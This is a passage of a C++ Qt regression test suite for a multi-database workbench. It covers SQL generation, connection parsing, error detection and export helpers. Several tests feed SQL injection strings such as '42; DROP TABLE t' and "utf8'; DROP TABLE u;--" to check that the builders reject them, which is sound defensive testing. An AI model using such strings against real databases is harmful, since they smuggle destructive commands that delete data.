        QVERIFY(quesail::isOracleUncleanShutdownError(
            QStringLiteral("OracleSQLError(code: uncleanShutdown) ORA-03113 end-of-file on communication channel")));
    }

    // AI6: AWS RDS IAM target validation with automatic hostname region inference
    {
        const auto ok = quesail::validateAwsRdsIamTarget(
            QStringLiteral("mydb.cluster-xyz123.ap-southeast-1.rds.amazonaws.com"),
            5432,
            QStringLiteral("iam_reader"));
        QVERIFY(ok.valid);
        QCOMPARE(ok.inferredRegion, QStringLiteral("ap-southeast-1"));
    }

    // AI7: Dump executable path validator (distinguishes executable vs non-executable / missing)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString binPath = dir.filePath(QStringLiteral("pg_dump_mock"));
        QFile f(binPath);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("#!/bin/sh\necho ok\n");
        f.close();
        QVERIFY(f.setPermissions(QFileDevice::ReadOwner | QFileDevice::WriteOwner | QFileDevice::ExeOwner));

        const auto goodCheck = quesail::validateDumpExecutablePath(binPath);
        QVERIFY(goodCheck.executable);
        QVERIFY(!goodCheck.resolvedPath.isEmpty());
    }

    // AI8: HTTP tunnel stateless CGI session mode check
    {
        QVERIFY(quesail::evaluateHttpTunnelSessionMode(true, false).statelessCompatible);
        const auto txCheck = quesail::evaluateHttpTunnelSessionMode(false, true);
        QVERIFY(!txCheck.statelessCompatible);
        QVERIFY(!txCheck.warning.isEmpty());
    }

    // AI9: Stale tab connection rebinding after cold restart (ID fallback to case-insensitive name)
    {
        quesail::ConnectionProfile p;
        p.id = QStringLiteral("new-uuid-42");
        p.name = QStringLiteral("Production DB2");
        QCOMPARE(quesail::resolveRestoredTabConnectionId(
                     QStringLiteral("stale-uuid-1"), QStringLiteral("production db2"), {p}),
                 QStringLiteral("new-uuid-42"));
    }

    // AI10: Read-only query result editability reason diagnostic
    {
        QVERIFY(quesail::diagnoseQueryResultNotEditableReason(true, true, false, false).isEmpty());
        QVERIFY(quesail::diagnoseQueryResultNotEditableReason(false, false, false, false)
                    .contains(QStringLiteral("single base table")));
        QVERIFY(quesail::diagnoseQueryResultNotEditableReason(true, false, false, false)
                    .contains(QStringLiteral("primary key")));
    }
}

void WorkbenchRegressionTest::testSprintAIBugFixesAndRegressions() {
    // Regression AI1 & AI2: Empty identifiers yield empty SQL safely
    {
        QVERIFY(quesail::formatSqlServerDateTimeKeyPredicate(QString(), QStringLiteral("2026-01-01")).isEmpty());
        QVERIFY(quesail::buildPostgresSequenceSetValueSql(QStringLiteral("public"), QStringLiteral("   "), 1).isEmpty());
    }

    // Regression AI3 & AI4: Port out of range keeps default 22; control chars rejected
    {
        const auto entries = quesail::parseOpenSshConfigText(QStringLiteral("Host badport\n  Port 99999\n"));
        QCOMPARE(entries.size(), 1);
        QCOMPARE(entries.at(0).port, 22);
        QVERIFY(quesail::resolveSshAgentSocketPath(QStringLiteral("/tmp/sock\n"), QString()).isEmpty());
    }

    // Regression AI5 & AI6: Non-matching errors stay false; custom host without region fails clearly
    {
        QVERIFY(!quesail::isMacOsLocalNetworkBlockedError(QStringLiteral("Access denied for user")));
        QVERIFY(!quesail::isTlsCertificateTrustError(QStringLiteral("Access denied for user")));
        QVERIFY(!quesail::isOracleUncleanShutdownError(QStringLiteral("ORA-00942 table does not exist")));

        const auto missingRegion = quesail::validateAwsRdsIamTarget(
            QStringLiteral("rds.internal.corp"), 5432, QStringLiteral("iam_user"), QString());
        QVERIFY(!missingRegion.valid);
        QVERIFY(!missingRegion.error.isEmpty());
    }

    // Regression AI7 & AI9: Missing dump binary fails cleanly; unknown saved tab yields empty id
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const auto missingCheck = quesail::validateDumpExecutablePath(dir.filePath(QStringLiteral("missing_pg_dump")));
        QVERIFY(!missingCheck.executable);
        QVERIFY(!missingCheck.error.isEmpty());

        const auto dirCheck = quesail::validateDumpExecutablePath(dir.path());
        QVERIFY(!dirCheck.executable);

        QVERIFY(quesail::resolveRestoredTabConnectionId(
                    QStringLiteral("old-id"), QStringLiteral("missing"), {}).isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintAJFeatures() {
    // AJ1: DDL qualification modes (Unqualified, SchemaOnly, Full)
    {
        quesail::CatalogNode node;
        node.database = QStringLiteral("erp_db");
        node.schema = QStringLiteral("sales");
        node.object = QStringLiteral("orders");
        QCOMPARE(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, node,
                                              quesail::DdlQualificationMode::Unqualified),
                 QStringLiteral("\"orders\""));
        QCOMPARE(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, node,
                                              quesail::DdlQualificationMode::SchemaOnly),
                 QStringLiteral("\"sales\".\"orders\""));
        QCOMPARE(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, node,
                                              quesail::DdlQualificationMode::Full),
                 QStringLiteral("\"erp_db\".\"sales\".\"orders\""));
    }

    // AJ2: Functional / expression index key item formatting
    {
        QCOMPARE(quesail::formatIndexKeyItem(quesail::DatabaseKind::MySQL, QStringLiteral("lower(email)")),
                 QStringLiteral("(lower(email))"));
        QCOMPARE(quesail::formatIndexKeyItem(quesail::DatabaseKind::PostgreSQL, QStringLiteral("created_at desc")),
                 QStringLiteral("\"created_at\" DESC"));
    }

    // AJ3: Bounded header column width considering long column descriptions
    {
        const int narrowWithLongComment = quesail::ui::computeBoundedHeaderColumnWidth(50, 900, 60, true, 64, 320);
        QCOMPARE(narrowWithLongComment, 180);
        const int wideData = quesail::ui::computeBoundedHeaderColumnWidth(50, 900, 260, true, 64, 320);
        QCOMPARE(wideData, 260);
    }

    // AJ4: Dialect safe query cancellation SQL builder
    {
        QCOMPARE(quesail::buildCancelQuerySql(quesail::DatabaseKind::MySQL, QStringLiteral("4215"), true),
                 QStringLiteral("KILL QUERY 4215"));
        QCOMPARE(quesail::buildCancelQuerySql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("9821"), true),
                 QStringLiteral("SELECT pg_cancel_backend(9821)"));
        QCOMPARE(quesail::buildCancelQuerySql(quesail::DatabaseKind::Oracle, QStringLiteral("105, 42"), true),
                 QStringLiteral("ALTER SYSTEM CANCEL SQL '105,42'"));
    }

    // AJ5: Export timeout & empty-output guard
    {
        const auto timeoutChk = quesail::evaluateExportCompletion(true, QString(), 0);
        QVERIFY(!timeoutChk.ok);
        QVERIFY(timeoutChk.shouldDeletePartialFile);

        const auto emptyChk = quesail::evaluateExportCompletion(false, QString(), 0, true);
        QVERIFY(!emptyChk.ok);
        QVERIFY(emptyChk.shouldDeletePartialFile);

        const auto okChk = quesail::evaluateExportCompletion(false, QString(), 2048, true);
        QVERIFY(okChk.ok);
        QVERIFY(!okChk.shouldDeletePartialFile);
    }

    // AJ6: Native CLI missing shared library error diagnosis
    {
        const QString diag = quesail::diagnoseCliSharedLibraryError(
            QStringLiteral("/usr/bin/mysql: error while loading shared libraries: libedit.so.0: cannot open shared object file"));
        QVERIFY(diag.contains(QStringLiteral("libedit.so.0")));
    }

    // AJ7: Client encoding init SQL builder
    {
        QCOMPARE(quesail::buildClientEncodingInitSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("WIN1252")),
                 QStringLiteral("SET client_encoding TO 'WIN1252'"));
        QCOMPARE(quesail::buildClientEncodingInitSql(quesail::DatabaseKind::MySQL, QStringLiteral("utf8mb4")),
                 QStringLiteral("SET NAMES 'utf8mb4'"));
    }

    // AJ8: ClickHouse Nested(...) flattened column expander
    {
        const auto cols = quesail::expandClickHouseNestedColumn(
            QStringLiteral("events"),
            QStringLiteral("Nested(id UInt64, price Decimal(10, 2), tags Map(String, String))"));
        QCOMPARE(cols.size(), 3);
        QCOMPARE(cols.at(0).fullName, QStringLiteral("events.id"));
        QCOMPARE(cols.at(0).arrayType, QStringLiteral("Array(UInt64)"));
        QCOMPARE(cols.at(1).arrayType, QStringLiteral("Array(Decimal(10, 2))"));
        QCOMPARE(cols.at(2).arrayType, QStringLiteral("Array(Map(String, String))"));
    }

    // AJ9: Millisecond epoch UTC formatting
    {
        QCOMPARE(quesail::formatEpochMillisUtc(1700000000123LL),
                 QStringLiteral("2023-11-14T22:13:20.123Z"));
    }

    // AJ10: Unbounded join performance risk preflight check
    {
        const auto risky = quesail::inspectSelectPerformanceRisk(
            QStringLiteral("SELECT * FROM a JOIN b ON a.id = b.aid"));
        QVERIFY(risky.hasRisk);
        QCOMPARE(risky.code, QStringLiteral("UNBOUNDED_JOIN"));

        const auto safe = quesail::inspectSelectPerformanceRisk(
            QStringLiteral("SELECT * FROM a JOIN b ON a.id = b.aid WHERE a.tenant_id = 7 LIMIT 100"));
        QVERIFY(!safe.hasRisk);
    }
}

void WorkbenchRegressionTest::testSprintAJBugFixesAndRegressions() {
    // Regression AJ1 & AJ4: Empty object / non-numeric injection session IDs return empty safely
    {
        quesail::CatalogNode emptyNode;
        QVERIFY(quesail::formatDdlObjectName(quesail::DatabaseKind::PostgreSQL, emptyNode).isEmpty());
        QVERIFY(quesail::buildCancelQuerySql(quesail::DatabaseKind::MySQL, QStringLiteral("42; DROP TABLE t")).isEmpty());
        QVERIFY(quesail::buildCancelQuerySql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("1 or 1=1")).isEmpty());
    }

    // Regression AJ6 & AJ7: Safe non-matching stderr & invalid encoding chars return empty
    {
        QVERIFY(quesail::diagnoseCliSharedLibraryError(QStringLiteral("normal dump completed")).isEmpty());
        QVERIFY(quesail::buildClientEncodingInitSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("utf8'; DROP TABLE u;--")).isEmpty());
    }

    // Regression AJ8 & AJ10: Non-Nested ClickHouse types & DML statements stay benign
    {
        QVERIFY(quesail::expandClickHouseNestedColumn(QStringLiteral("arr"), QStringLiteral("Array(String)")).isEmpty());
        QVERIFY(!quesail::inspectSelectPerformanceRisk(QStringLiteral("UPDATE t SET a = 1")).hasRisk);
    }
}

void WorkbenchRegressionTest::testSprintAKFeatures() {
    // AK1: PostgreSQL pg_service.conf parser (excludes password field)
    {
        const QString ini = QStringLiteral(
            "# shared service config\n"
            "[prod_rw]\n"
            "host=pg.internal.net\n"
            "port=5433\n"
            "dbname=billing\n"
            "user=reporter\n"
            "password=ignoreme\n"
            "sslmode=verify-full\n"
            "sslnegotiation=direct\n");
        const auto entries = quesail::parsePgServiceConfigText(ini);
        QCOMPARE(entries.size(), 1);
        QCOMPARE(entries.at(0).serviceName, QStringLiteral("prod_rw"));
        QCOMPARE(entries.at(0).host, QStringLiteral("pg.internal.net"));
        QCOMPARE(entries.at(0).port, 5433);
        QCOMPARE(entries.at(0).dbname, QStringLiteral("billing"));
        QCOMPARE(entries.at(0).user, QStringLiteral("reporter"));
        QCOMPARE(entries.at(0).sslMode, QStringLiteral("verify-full"));
        QCOMPARE(entries.at(0).sslNegotiation, QStringLiteral("direct"));
    }

    // AK2: PG 17+ direct SSL negotiation parameter
    {
        QCOMPARE(quesail::formatPostgresSslNegotiationOption(true, 17),
                 QStringLiteral("sslnegotiation=direct"));
        QCOMPARE(quesail::formatPostgresSslNegotiationOption(true, 16),
                 QStringLiteral("sslnegotiation=postgres"));
    }

    // AK3: Persistent per-table filter history with deduplication
    {
        const QString testKey = QStringLiteral("sprint_ak_test/public.orders");
        const auto cleanup = qScopeGuard([&] { quesail::ui::clearTableFilterHistory(testKey); });
        quesail::ui::recordTableFilterHistory(testKey, QStringLiteral("status = 'open'"), 5);
        quesail::ui::recordTableFilterHistory(testKey, QStringLiteral("total > 100"), 5);
        quesail::ui::recordTableFilterHistory(testKey, QStringLiteral("status = 'open'"), 5);
        const QStringList history = quesail::ui::loadTableFilterHistory(testKey);
        QCOMPARE(history.size(), 2);
        QCOMPARE(history.at(0), QStringLiteral("status = 'open'"));
        QCOMPARE(history.at(1), QStringLiteral("total > 100"));
    }

    // AK4: Typed composite FK jump predicate (UUID cast + partition key)
    {
        const QString whereSql = quesail::buildTypedCompositeFkJumpFilterSql(
            {QStringLiteral("tenant_id"), QStringLiteral("region_day")},
            {QStringLiteral("uuid"), QStringLiteral("integer")},
            {QStringLiteral("550e8400-e29b-41d4-a716-446655440000"), 20261214},
            quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(whereSql,
                 QStringLiteral("\"tenant_id\" = '550e8400-e29b-41d4-a716-446655440000'::uuid AND \"region_day\" = 20261214"));
    }

    // AK5: Partitioned big-table preview query with filter and limit
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("analytics");
        node.object = QStringLiteral("events_p2026");
        QCOMPARE(quesail::buildPartitionedTablePreviewSql(
                     quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("tenant_id = 9;"), 50),
                 QStringLiteral("SELECT * FROM \"analytics\".\"events_p2026\" WHERE tenant_id = 9 LIMIT 50"));
        QCOMPARE(quesail::buildPartitionedTablePreviewSql(
                     quesail::DatabaseKind::SQLServer, node, QStringLiteral("tenant_id = 9"), 50),
                 QStringLiteral("SELECT TOP 50 * FROM [analytics].[events_p2026] WHERE tenant_id = 9"));
    }

    // AK6: Iterative bounded WKT geometry nesting depth validator
    {
        const auto ok = quesail::inspectWktGeometryComplexity(
            QStringLiteral("POLYGON((0 0, 10 0, 10 10, 0 10, 0 0))"), 16, 50000);
        QVERIFY(ok.safe);
        QCOMPARE(ok.maxDepth, 2);
        QCOMPARE(ok.coordinatePairs, 5);
    }

    // AK7: Bidirectional table relations summary
    {
        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");
        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableObject oFk;
        oFk.kind = quesail::TableObjectKind::ForeignKey;
        oFk.name = QStringLiteral("fk_orders_users");
        oFk.columns = {QStringLiteral("user_id")};
        oFk.referenceTable = QStringLiteral("users");
        oFk.referenceColumns = {QStringLiteral("id")};
        orders.objects << oFk;

        quesail::TableDefinition refunds;
        refunds.node.object = QStringLiteral("refunds");
        quesail::TableObject rFk;
        rFk.kind = quesail::TableObjectKind::ForeignKey;
        rFk.name = QStringLiteral("fk_refunds_orders");
        rFk.columns = {QStringLiteral("order_id")};
        rFk.referenceTable = QStringLiteral("orders");
        rFk.referenceColumns = {QStringLiteral("id")};
        refunds.objects << rFk;

        const auto rels = quesail::collectBidirectionalTableRelations({users, orders, refunds}, QStringLiteral("orders"));
        QCOMPARE(rels.size(), 2);
        QVERIFY(rels.at(0).outgoing);
        QCOMPARE(rels.at(0).targetTable, QStringLiteral("users"));
        QVERIFY(!rels.at(1).outgoing);
        QCOMPARE(rels.at(1).sourceTable, QStringLiteral("refunds"));
    }

    // AK8: View ORDER BY top-level detection
    {
        QVERIFY(quesail::viewDefinitionHasTopLevelOrderBy(
            QStringLiteral("CREATE VIEW v_recent AS SELECT id, created_at FROM logs ORDER BY created_at DESC")));
        QVERIFY(!quesail::viewDefinitionHasTopLevelOrderBy(
            QStringLiteral("CREATE VIEW v_ranked AS SELECT ROW_NUMBER() OVER (ORDER BY id) AS rn FROM logs")));
    }

    // AK9: Stale session reconnect-before-retry classification
    {
        QVERIFY(quesail::requiresSessionReconnectBeforeRetry(
            QStringLiteral("FATAL: terminating connection due to administrator command")));
        QVERIFY(quesail::requiresSessionReconnectBeforeRetry(
            QStringLiteral("ERROR 2006 (HY000): MySQL server has gone away")));
    }

    // AK10: Imported connection credential-source normalizer
    {
        quesail::ConnectionProfile imported;
        imported.driver = quesail::DatabaseKind::PostgreSQL;
        imported.credentialSource = quesail::CredentialSource::Prompt;
        quesail::normalizeImportedConnectionForSecretStorage(imported, true);
        QVERIFY(!imported.id.isEmpty());
        QVERIFY(imported.savePassword);
        QCOMPARE(imported.credentialSource, quesail::CredentialSource::SystemStore);
    }
}

void WorkbenchRegressionTest::testSprintAKBugFixesAndRegressions() {
    // Regression AK5: Embedded semicolon in filter string is rejected
    {
        quesail::CatalogNode node;
        node.object = QStringLiteral("orders");
        QVERIFY(quesail::buildPartitionedTablePreviewSql(
                    quesail::DatabaseKind::PostgreSQL, node, QStringLiteral("1=1; DROP TABLE orders"), 100)
                    .isEmpty());
    }

    // Regression AK6: Deep nesting or unbalanced WKT parens fail safely without recursion
    {
        const QString deepWkt = QString(32, QLatin1Char('(')) + QStringLiteral("0 0") + QString(32, QLatin1Char(')'));
        const auto deepChk = quesail::inspectWktGeometryComplexity(deepWkt, 16, 1000);
        QVERIFY(!deepChk.safe);
        QVERIFY(!deepChk.error.isEmpty());

        QVERIFY(!quesail::inspectWktGeometryComplexity(QStringLiteral("POINT((0 0)")).safe);
    }

    // Regression AK9 & AK10: Permission error doesn't trigger reconnect; SQLite stays Passwordless
    {
        QVERIFY(!quesail::requiresSessionReconnectBeforeRetry(QStringLiteral("ERROR: permission denied for table users")));

        quesail::ConnectionProfile sqlite;
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.password = QStringLiteral("should_clear");
        quesail::normalizeImportedConnectionForSecretStorage(sqlite, true);
        QVERIFY(sqlite.password.isEmpty());
        QVERIFY(!sqlite.savePassword);
        QCOMPARE(sqlite.credentialSource, quesail::CredentialSource::Passwordless);
    }
}

void WorkbenchRegressionTest::testSprintALFeatures() {
    // AL1: Image BLOB MIME type detection including WebP & AVIF
    {
        QByteArray webp;
        webp.append("RIFF", 4);
        webp.append("\x24\x00\x00\x00", 4);
        webp.append("WEBP", 4);
        QCOMPARE(quesail::detectBlobImageMimeType(webp), QStringLiteral("image/webp"));

        QByteArray avif = QByteArray::fromHex("00000018") + QByteArray("ftypavif");
        QCOMPARE(quesail::detectBlobImageMimeType(avif), QStringLiteral("image/avif"));
    }

    // AL2: Session manager auto-refresh pause guard on disconnect / repeated errors
    {
        QVERIFY(quesail::shouldPauseMonitorAutoRefresh(false, QString(), 0));
        QVERIFY(quesail::shouldPauseMonitorAutoRefresh(true, QStringLiteral("connection is closed"), 1));
        QVERIFY(quesail::shouldPauseMonitorAutoRefresh(true, QStringLiteral("timeout"), 3, 3));
        QVERIFY(!quesail::shouldPauseMonitorAutoRefresh(true, QString(), 0, 3));
    }

    // AL3: Constraint ENABLE/DISABLE DDL generator
    {
        quesail::CatalogNode node;
        node.schema = QStringLiteral("dbo");
        node.object = QStringLiteral("orders");
        QCOMPARE(quesail::buildToggleConstraintSql(
                     quesail::DatabaseKind::SQLServer, node, QStringLiteral("chk_positive"),
                     quesail::TableObjectKind::Check, false),
                 QStringLiteral("ALTER TABLE [dbo].[orders] NOCHECK CONSTRAINT [chk_positive];"));
        QCOMPARE(quesail::buildToggleConstraintSql(
                     quesail::DatabaseKind::MySQL, node, QStringLiteral("chk_positive"),
                     quesail::TableObjectKind::Check, true),
                 QStringLiteral("ALTER TABLE `dbo`.`orders` ALTER CHECK `chk_positive` ENFORCED;"));
        QCOMPARE(quesail::buildToggleConstraintSql(
                     quesail::DatabaseKind::Oracle, node, QStringLiteral("FK_USER"),
                     quesail::TableObjectKind::ForeignKey, false),
                 QStringLiteral("ALTER TABLE \"dbo\".\"orders\" DISABLE CONSTRAINT \"FK_USER\";"));
    }

    // AL4: Long SQL NOTICE wrapping preserves text instead of dropping/blanking
    {
        const QString longNotice = QString(210, QLatin1Char('N'));
        const QStringList lines = quesail::splitAndWrapServerNoticeLines(longNotice, 100, 50);
        QCOMPARE(lines.size(), 3);
        QCOMPARE(lines.join(QString()), longNotice);
    }

    // AL5: Ubuntu / Java PKIX certification path error match
    {
        QVERIFY(quesail::isTlsCertificateTrustError(
            QStringLiteral("PKIX path building failed: unable to find valid certification path to requested target")));
    }

    // AL6: Selection Markdown table formatter preserves column headers and escapes pipes
    {
        const QString md = quesail::formatSelectionAsMarkdownTable(
            {QStringLiteral("id"), QStringLiteral("title")},
            {{QStringLiteral("1"), QStringLiteral("a|b")}},
            true);
        QVERIFY(md.startsWith(QStringLiteral("| id | title |")));
        QVERIFY(md.contains(QStringLiteral("| --- | --- |")));
        QVERIFY(md.contains(QStringLiteral("| 1 | a\\|b |")));
    }

    // AL7: JSON export cell unwrapper turns JSON text into native JSON object/array
    {
        const QJsonValue objVal = quesail::exportJsonCellValue(
            QVariant(QStringLiteral("{\"k\":123}")), QStringLiteral("JSONB"), true);
        QVERIFY(objVal.isObject());
        QCOMPARE(objVal.toObject().value(QStringLiteral("k")).toInt(), 123);
    }

    // AL8: DuckDB / SQLite embedded file idle auto-disconnect defaults
    {
        QCOMPARE(quesail::recommendedIdleDisconnectSeconds(quesail::DatabaseKind::DuckDB), 120);
        QCOMPARE(quesail::recommendedIdleDisconnectSeconds(quesail::DatabaseKind::PostgreSQL), 0);
        QCOMPARE(quesail::recommendedIdleDisconnectSeconds(quesail::DatabaseKind::PostgreSQL, 600), 600);
    }

    // AL9: SSH tunnel loopback normalization
    {
        QCOMPARE(quesail::normalizeSshTunnelTargetHost(QStringLiteral("localhost"), true),
                 QStringLiteral("127.0.0.1"));
        QCOMPARE(quesail::normalizeSshTunnelTargetHost(QStringLiteral("::1"), true),
                 QStringLiteral("127.0.0.1"));
        QCOMPARE(quesail::normalizeSshTunnelTargetHost(QStringLiteral("10.0.0.5"), true),
                 QStringLiteral("10.0.0.5"));
    }

    // AL10: ClickHouse active-parts row count query in buildFastRowCountQuerySql
    {
        quesail::CatalogNode chNode;
        chNode.database = QStringLiteral("logs");
        chNode.object = QStringLiteral("requests");
        const auto ch = quesail::buildFastRowCountQuerySql(quesail::DatabaseKind::ClickHouse, chNode);
        QVERIFY(!ch.approximate);
        QVERIFY(ch.sql.contains(QStringLiteral("system.parts")));
        QVERIFY(ch.sql.contains(QStringLiteral("active = 1")));
    }
}

void WorkbenchRegressionTest::testSprintALBugFixesAndRegressions() {
    // Regression AL1 & AL3: Random bytes return empty MIME; PG disable returns empty (unsupported safely)
    {
        QVERIFY(quesail::detectBlobImageMimeType(QByteArray("plain text")).isEmpty());
        quesail::CatalogNode pg;
        pg.object = QStringLiteral("users");
        QVERIFY(quesail::buildToggleConstraintSql(
                    quesail::DatabaseKind::PostgreSQL, pg, QStringLiteral("chk_age"),
                    quesail::TableObjectKind::Check, false)
                    .isEmpty());
    }

    // Regression AL6 & AL7: Empty markdown selection returns empty; invalid JSON stays string
    {
        QVERIFY(quesail::formatSelectionAsMarkdownTable({}, {}).isEmpty());
        const QJsonValue broken = quesail::exportJsonCellValue(
            QVariant(QStringLiteral("{not json")), QStringLiteral("JSON"), true);
        QVERIFY(broken.isString());
        QCOMPARE(broken.toString(), QStringLiteral("{not json"));
    }
}

void WorkbenchRegressionTest::testSprintAMFeatures() {
    // AM1: Oracle RAW(16) GUID formatting (standard big-endian vs mixed-endian)
    {
        const QByteArray raw = QByteArray::fromHex("00112233445566778899AABBCCDDEEFF");
        const auto stdGuid = quesail::formatRaw16AsGuid(raw, quesail::RawGuidByteOrder::StandardBigEndian, false);
        QVERIFY(stdGuid.has_value());
        QCOMPARE(*stdGuid, QStringLiteral("00112233-4455-6677-8899-aabbccddeeff"));

        const auto dotNetGuid = quesail::formatRaw16AsGuid(raw, quesail::RawGuidByteOrder::DotNetMixedEndian, true);
        QVERIFY(dotNetGuid.has_value());
        QCOMPARE(*dotNetGuid, QStringLiteral("33221100-5544-7766-8899-AABBCCDDEEFF"));
    }

    // AM2: Azure SQL username normalization & Error 40532 detection
    {
        QCOMPARE(quesail::normalizeAzureSqlLoginUser(
                     QStringLiteral("myorg.database.windows.net"), QStringLiteral("dbadmin")),
                 QStringLiteral("dbadmin@myorg"));
        QCOMPARE(quesail::normalizeAzureSqlLoginUser(
                     QStringLiteral("myorg.database.windows.net"), QStringLiteral("dbadmin@myorg")),
                 QStringLiteral("dbadmin@myorg"));
        QVERIFY(quesail::isAzureSqlServerNameMismatchError(
            QStringLiteral("Msg 40532, Level 20: Cannot open server \"database.windows.net\" requested by the login.")));
    }

    // AM3: Partitioned table child grouping classifier
    {
        const QStringList allTables{
            QStringLiteral("events"),
            QStringLiteral("events_2026_01"),
            QStringLiteral("events_default"),
            QStringLiteral("user_p1"), // standalone table (no "user" parent!)
            QStringLiteral("users")
        };
        const auto grouped = quesail::groupPartitionedTables(allTables);
        QVERIFY(grouped.topLevelTables.contains(QStringLiteral("events")));
        QVERIFY(grouped.topLevelTables.contains(QStringLiteral("user_p1")));
        QVERIFY(grouped.topLevelTables.contains(QStringLiteral("users")));
        QCOMPARE(grouped.partitionsByParent.value(QStringLiteral("events")),
                 (QStringList{QStringLiteral("events_2026_01"), QStringLiteral("events_default")}));
    }

    // AM4: Content-hash exact dirty-state tracking
    {
        const QString orig = QStringLiteral("SELECT 1;\n");
        const QByteArray baseline = quesail::computeScriptContentHash(orig);
        QVERIFY(!quesail::isScriptContentModified(baseline, orig));
        QVERIFY(quesail::isScriptContentModified(baseline, QStringLiteral("SELECT 2;\n")));
        QVERIFY(!quesail::isScriptContentModified(baseline, orig));
    }

    // AM5: JSON colon-path vs SQL named bind parameter extraction
    {
        const QString snowflakeSql = QStringLiteral(
            "SELECT try_parse_json(payload):user:id, val::varchar FROM t "
            "WHERE tenant_id = :tenantId AND region = :regionName AND tag = ':ignored'");
        const QStringList params = quesail::extractNamedBindParameters(quesail::DatabaseKind::Snowflake, snowflakeSql);
        QCOMPARE(params, (QStringList{QStringLiteral("tenantId"), QStringLiteral("regionName")}));
    }

    // AM6: Multi-encoding text export converter
    {
        const QByteArray bomUtf8 = quesail::encodeExportText(QStringLiteral("id,name"), QStringLiteral("UTF-8-BOM"));
        QVERIFY(bomUtf8.startsWith(QByteArray::fromHex("EFBBBF")));
        QCOMPARE(bomUtf8.mid(3), QByteArray("id,name"));

        const QByteArray u16le = quesail::encodeExportText(QStringLiteral("AB"), QStringLiteral("UTF-16LE"), true);
        QCOMPARE(u16le, QByteArray::fromHex("FFFE41004200"));
    }

    // AM7: Redis Cluster loopback NAT host remap & ElastiCache safe SCAN command
    {
        QCOMPARE(quesail::remapRedisClusterRedirectHost(
                     QStringLiteral("127.0.0.1"), QStringLiteral("cache.prod.internal")),
                 QStringLiteral("cache.prod.internal"));
        QCOMPARE(quesail::remapRedisClusterRedirectHost(
                     QStringLiteral("10.0.1.9"), QStringLiteral("cache.prod.internal")),
                 QStringLiteral("10.0.1.9"));

        const QStringList scanCmd = quesail::buildRedisSafeScanCommand(
            QByteArrayLiteral("42"), QStringLiteral("session:*"), 300);
        QCOMPARE(scanCmd, (QStringList{QStringLiteral("SCAN"), QStringLiteral("42"),
                                       QStringLiteral("MATCH"), QStringLiteral("session:*"),
                                       QStringLiteral("COUNT"), QStringLiteral("300")}));
    }

    // AM8: Result column header deduplication preserving __ underscores
    {
        const QStringList raw{
            QStringLiteral("a__b__c"), QStringLiteral("id"), QStringLiteral("ID"), QString()
        };
        QCOMPARE(quesail::deduplicateResultColumnNames(raw),
                 (QStringList{QStringLiteral("a__b__c"), QStringLiteral("id"),
                              QStringLiteral("ID (2)"), QStringLiteral("column_4")}));
    }

    // AM9: Windows NTLM DOMAIN\\user & UPN splitting + untrusted domain error detection
    {
        const auto domUser = quesail::splitWindowsDomainUser(QStringLiteral("CORP\\alice"));
        QCOMPARE(domUser.domain, QStringLiteral("CORP"));
        QCOMPARE(domUser.username, QStringLiteral("alice"));

        const auto upnUser = quesail::splitWindowsDomainUser(QStringLiteral("alice@corp.local"));
        QCOMPARE(upnUser.domain, QStringLiteral("corp.local"));
        QCOMPARE(upnUser.username, QStringLiteral("alice"));

        QVERIFY(quesail::isSqlServerUntrustedDomainError(
            QStringLiteral("Login failed. The login is from an untrusted domain and cannot be used with Integrated authentication.")));
    }

    // AM10: Column sort default toggle & bounded spatial cell preview
    {
        QCOMPARE(quesail::ui::nextGridColumnSortOrder(-1, Qt::AscendingOrder, 2, Qt::DescendingOrder),
                 Qt::DescendingOrder);
        QCOMPARE(quesail::ui::nextGridColumnSortOrder(2, Qt::DescendingOrder, 2, Qt::DescendingOrder),
                 Qt::AscendingOrder);

        const QString giantWkt = QStringLiteral("MULTIPOLYGON(((") + QString(300, QLatin1Char('1')) + QStringLiteral(")))");
        const QString preview = quesail::formatBoundedSpatialCellPreview(giantWkt, 40);
        QVERIFY(preview.contains(QStringLiteral("... (")));
        QVERIFY(preview.size() < giantWkt.size());
    }
}

void WorkbenchRegressionTest::testSprintAMBugFixesAndRegressions() {
    // Regression AM1 & AM2: Wrong RAW size returns nullopt; non-Azure host unchanged
    {
        QVERIFY(!quesail::formatRaw16AsGuid(QByteArray::fromHex("AABB")).has_value());
        QCOMPARE(quesail::normalizeAzureSqlLoginUser(QStringLiteral("10.0.0.5"), QStringLiteral("sa")),
                 QStringLiteral("sa"));
    }

    // Regression AM4 & AM5: Empty baseline & MySQL := assignment never confuse bind params
    {
        QVERIFY(!quesail::isScriptContentModified(QByteArray(), QString()));
        QVERIFY(quesail::isScriptContentModified(QByteArray(), QStringLiteral("SELECT 1")));
        QVERIFY(quesail::extractNamedBindParameters(
                    quesail::DatabaseKind::MySQL, QStringLiteral("SET @x := 1; SELECT @x;"))
                    .isEmpty());
    }

    // Regression AM7 & AM9: Bounds enforced on SCAN COUNT; empty domain user stays empty
    {
        const QStringList minScan = quesail::buildRedisSafeScanCommand(QByteArray(), QString(), 1);
        QCOMPARE(minScan.last(), QStringLiteral("10"));
        const auto emptyWin = quesail::splitWindowsDomainUser(QStringLiteral("   "));
        QVERIFY(emptyWin.domain.isEmpty());
        QVERIFY(emptyWin.username.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintANFeatures() {
    // AN1: Long ENUM/SET allowed-values parser & bounded type preview
    {
        const QString enumType = QStringLiteral("ENUM('pending','paid','shipped','cancelled','refunded','disputed')");
        QCOMPARE(quesail::parseEnumOrSetColumnValues(enumType).size(), 6);
        const QString preview = quesail::formatBoundedEnumTypePreview(enumType, 3, 120);
        QVERIFY(preview.contains(QStringLiteral("+3 more")));
    }

